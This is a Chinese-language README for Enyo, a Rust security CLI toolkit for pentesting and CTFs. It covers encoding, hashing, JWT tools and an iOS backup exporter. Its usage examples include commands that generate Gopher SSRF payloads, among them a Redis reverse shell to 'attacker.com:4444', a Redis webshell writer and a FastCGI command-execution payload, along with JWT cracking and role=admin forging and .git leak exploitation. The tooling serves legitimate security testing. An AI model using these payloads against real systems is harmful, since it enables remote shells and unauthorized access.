<p align="center">
  <img src="https://img.shields.io/badge/Rust-2021-orange?logo=rust" alt="Rust 2021">
  <img src="https://img.shields.io/badge/License-MIT-blue" alt="MIT License">
  <img src="https://img.shields.io/badge/Version-0.1.2-green" alt="Version">
</p>

<h1 align="center">⚔️ Enyo</h1>

<p align="center">
  <b>终端里的网络安全瑞士军刀</b>
</p>

<p align="center">
  基于 Rust 构建的命令行工具集，提供多种安全与编码工具，适用于渗透测试、CTF 竞赛以及日常开发任务。
</p>

---

## ✨ 功能特性

### 🔐 编码与解码

| 命令    | 别名 | 说明                                           |
| ------- | ---- | ---------------------------------------------- |
| `basex` | `bx` | Base 编码/解码（Base16/32/36/58/62/64/91/100） |
| `basic` | -    | URL 编码/解码、Hex、ASCII、XOR、随机字符串     |

### 🔒 密码学

| 命令      | 别名  | 说明                                                                |
| --------- | ----- | ------------------------------------------------------------------- |
| `hash`    | -     | 哈希函数（MD2/4/5、SHA1/2/3、RIPEMD160、bcrypt、MySQL、NTLM、HMAC） |
| `hashpow` | `pow` | 哈希工作量证明暴力破解（MD5/SHA1）                                  |
| `encrypt` | `enc` | 使用 AES-CTR 的文件加密                                             |

### 🔑 认证

| 命令      | 别名  | 说明                    |
| --------- | ----- | ----------------------- |
| `jwttool` | `jwt` | JWT 打印/破解/修改/创建 |

### 🌐 网络与安全

| 命令      | 别名  | 说明                                        |
| --------- | ----- | ------------------------------------------- |
| `gopher`  | `gop` | 生成 Gopher SSRF 载荷（FastCGI/HTTP/Redis） |
| `githack` | `gh`  | Git 目录泄露利用工具                        |

### 🛠️ 实用工具

| 命令         | 别名   | 说明                          |
| ------------ | ------ | ----------------------------- |
| `timestamp`  | `ts`   | 解析与转换时间戳              |
| `qrcode`     | `qr`   | 二维码生成与解析              |
| `uuid`       | `uid`  | 生成 UUID v4 / v7             |
| `parser`     | -      | 解析 DS_Store、/proc/net 文件 |
| `xapple`     | -      | 从 iOS 备份中导出文件         |
| `completion` | `comp` | 生成 shell 补全脚本           |

---

## 📦 安装

### 从源码安装

```bash
# 克隆仓库
git clone https://github.com/virzz/enyo-rs.git
cd enyo-rs

# 构建 release 版本
cargo build --release

# 安装到 ~/.cargo/bin
cargo install --path . --bin enyo
```

### 通过 Homebrew 安装（macOS）

```bash
brew tap virzz/enyo
brew install enyo
```

Enyo 不再内置 `llmapi`。需要代理时，请单独安装 [llmapi-rs](https://github.com/virzz/llmapi-rs)，直接运行 `llmapi`。

---

## 🚀 快速开始

### iOS 备份导出

```bash
# 在系统标准目录中查找本地 iOS 备份
enyo xapple backups

# 使用备份的 UUID 前缀查看信息（info 为默认行为）
enyo xapple 00008110 info
enyo xapple 00008110

# 列出匹配的文件（仅读取解密后的 manifest）
enyo xapple 00008110 list --domain HomeDomain --path Library/SMS

# UUID 前缀同样适用于导出
enyo xapple 00008110 -o ./ios-export

# 导出到 ~/.cache/enyo/xapple/<完整-uuid> 而非指定目录
enyo xapple 00008110 export

# 将未加密的 Finder/iTunes 备份导出到新目录
enyo xapple /path/to/DEVICE_UDID -o ./ios-export

# 加密备份在未提供凭据时会无回显地提示输入密码
enyo xapple /path/to/DEVICE_UDID -o ./ios-export

# 通过环境变量（或 --password）提供凭据以跳过提示
XAPPLE_PASSWORD='backup-password' enyo xapple /path/to/DEVICE_UDID -o ./ios-export

# 从某个域导出指定文件或目录
enyo xapple /path/to/DEVICE_UDID -o ./messages \
  --domain HomeDomain --path Library/SMS

# 使用预先派生的十六进制密钥替代密码
XAPPLE_KEY='hex-key' enyo xapple /path/to/DEVICE_UDID -o ./ios-export
```

`list` 仅缓存解密后的 manifest；`export` 还会将所选载荷文件解密到
`~/.cache/enyo/xapple/<完整-uuid>`，并自动创建目录。使用 `--app` 仅解密/导出
`AppDomain*`（包括分组和插件），或使用 `--sys` 处理所有其他域。这两个标志互斥；
两者都不指定时选择全部域。例如：

```bash
enyo xapple 00008110 export --app
enyo xapple 00008110 list --sys
```

缓存包含明文 `Manifest.db`、未加密的 `Manifest.plist` 以及一个 `.source` 标记。
`Manifest.db` 会直接解密到缓存中，因此系统临时目录不会残留明文备份数据。该标记
记录了源 `Manifest.plist` 与 `Manifest.db` 的大小和修改时间，因此同一设备更新的
备份会重建缓存，而不会复用过期路径或文件内容。缓存目录限制为当前用户访问
（Unix 上为 `0700`）。
列表从 `Manifest.db` 查询，不使用单独的 `.list` 文件。
缓存文件使用 `<fileID 前两个字符>/<fileID>` 的路径以避免大小写冲突。
目录和符号链接不会作为条目导出。`--domain`、`--path`、`--app` 和 `--sys`
同时限制列出与解密的内容。
`export -o` 会将所选文件按 `domain/relativePath` 布局复制到指定目录，并在需要时
创建该目录及其父目录。未指定 `-o` 时，导出返回缓存目录。

已原子发布到缓存的现有文件会被复用而无需重新认证。
Manifest 中的大小可能与快照大小不同；解密后的数据会被完整保留。
所选范围内缺失的文件会被原子解密，已完成的文件会保留以便重试。App 与系统导出
会累积在同一缓存中。`export -o` 目录中已存在的文件保持不变，因此中断的复制可以
通过再次运行相同命令继续。源备份以只读方式访问。

已验证成功的密码（来自提示、`--password` 或 `XAPPLE_PASSWORD`）会以明文形式保存到
`~/.config/enyo/xapple/.<完整-uuid>`（Unix 上目录模式 `0700`，文件模式 `0600`）。
显式提供的凭据优先于缓存。否则使用缓存的密码，过期的密码会触发新的提示。
未加密备份会忽略凭据。失败的密码和派生密钥永不保存。删除密码文件即可清除。

此命令使用 `crabapple`（GPL-3.0-or-later）。

`xapple backups` 在 macOS 上检查 `~/Library/Application Support/MobileSync/Backup`
目录。在 Windows 上检查 `%USERPROFILE%\Apple\MobileSync\Backup` 和
`%APPDATA%\Apple Computer\MobileSync\Backup`。它会列出设备名称、iOS 版本、UDID、
加密状态和备份路径，且不会要求输入密码。没有标准 iOS 备份目录的系统会报告未找到
备份。UUID 前缀以不区分大小写的方式匹配，且必须唯一确定一个备份；歧义匹配会报告
候选路径。`info` 无需密码即可读取元数据。`list` 显示文件 ID、域、相对路径和大小，
并支持与 export 相同的域/路径过滤及认证选项。完整备份路径也可用于 `info` 和 `list`。
删除已解密的备份目录可强制重新解密，例如在原始备份已经变更之后。旧的 `.list`
文件会被忽略。

### Base 编码

```bash
# Base64 编码
enyo basex b64e "Hello World"
# 输出: SGVsbG8gV29ybGQ=

# Base64 解码
enyo bx b64d "SGVsbG8gV29ybGQ="
# 输出: Hello World

# 自动检测并解码（fuzzing 模式）
enyo bx "SGVsbG8gV29ybGQ="
```

### 哈希计算

```bash
# MD5 哈希
enyo hash md5 "password"
# 输出: 5f4dcc3b5aa765d61d8327deb882cf99

# SHA256 哈希
enyo hash sha2 -t 256 "password"

# 使用 HMAC 的 SHA256
enyo hash sha2 -t 256 -s "secret_key" "message"

# 生成 bcrypt
enyo hash bcrypt gen "password"

# MySQL 密码哈希
enyo hash mysql5 "password"
```

### JWT 工具

```bash
# 打印 JWT 内容
enyo jwt jwtp "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."

# 修改 JWT claims
enyo jwt jwtm -t "token" -c "role=admin" -s "secret"

# 破解 JWT 密钥
enyo jwt jwtc -t "token" -m 1 -l 6

# 创建新的 JWT
enyo jwt jwtg -c "name=test" -c "role=admin" -s "secret"
```

### Gopher SSRF 载荷

```bash
# FastCGI 利用载荷
enyo gopher fastcgi -t "127.0.0.1:9000" -c "id"

# Redis 写入 webshell
enyo gopher webshell -t "127.0.0.1:6379" -n "shell.php"

# Redis 反弹 shell
enyo gopher reverse -t "127.0.0.1:6379" -r "attacker.com:4444"
```

### Git 泄露利用

```bash
# 利用 .git 目录泄露
enyo githack "http://example.com/.git/"
```

### 基础工具

```bash
# URL 编码
enyo basic urle "hello world"
# 输出: hello%20world

# Hex 转字符串
enyo basic h2s "48656c6c6f"
# 输出: Hello

# 生成随机字符串
enyo basic rstr 16 -x  # 16 字符的十六进制字符串

# 对两个字符串进行 XOR
enyo basic xor "aaaa" "1111"
```

### 文件加密

```bash
# 加密文件
enyo encrypt -k "12345678901234567890123456789012" file.txt

# 检查文件是否已加密
enyo encrypt -c file.txt
```

### 时间戳

传入的日期时间按 UTC 解析；负数 Unix 秒受支持。任一输入或输出格式无效时，整批返回错误，不输出部分结果。

```bash
# 获取当前时间戳
enyo ts

# 时间戳转日期时间
enyo ts 1736441819
# 输出: 2025-01-09 16:56:59

# 日期时间转时间戳
enyo ts "2025-01-09 16:56:59"
# 输出: 1736441819
```

### 二维码

```bash
# 在终端生成二维码
enyo qr qrgen "https://example.com"

# 生成二维码到文件
enyo qr qrgen -o qrcode.png "https://example.com"

# 二进制字符串转二维码
enyo qr qrbs "100110101001..."
```

---

## 🔧 Shell 补全

生成 shell 补全脚本：

```bash
# Bash
enyo completion bash > ~/.bash_completion.d/enyo

# Zsh
enyo completion zsh > ~/.zfunc/_enyo

# Fish
enyo completion fish > ~/.config/fish/completions/enyo.fish

# PowerShell
enyo completion powershell > enyo.ps1
```

---

## 📖 工作区 Crates

CLI 与各命令模块组织为一个 Cargo 工作区：

```bash
# 构建主 CLI
cargo build --release

# 测试所有工作区成员
cargo test --workspace
```

- `src`：根 `enyo` 包的源码目录
- `crates/core`：共享的输入/输出与 action trait
- `crates/*`：每个命令模块对应一个库 crate

---

## 🧪 开发

```bash
# 运行测试
cargo test

# 运行 clippy
cargo clippy

# 格式化代码
cargo fmt

# 构建文档
cargo doc --open
```

---

## 📜 许可证

本项目基于 MIT 许可证发布，详见 [LICENSE](LICENSE) 文件。

---

<p align="center">
  <i>名称源自 Enyo（Ἐνυώ）——希腊战争与毁灭女神</i>
</p>
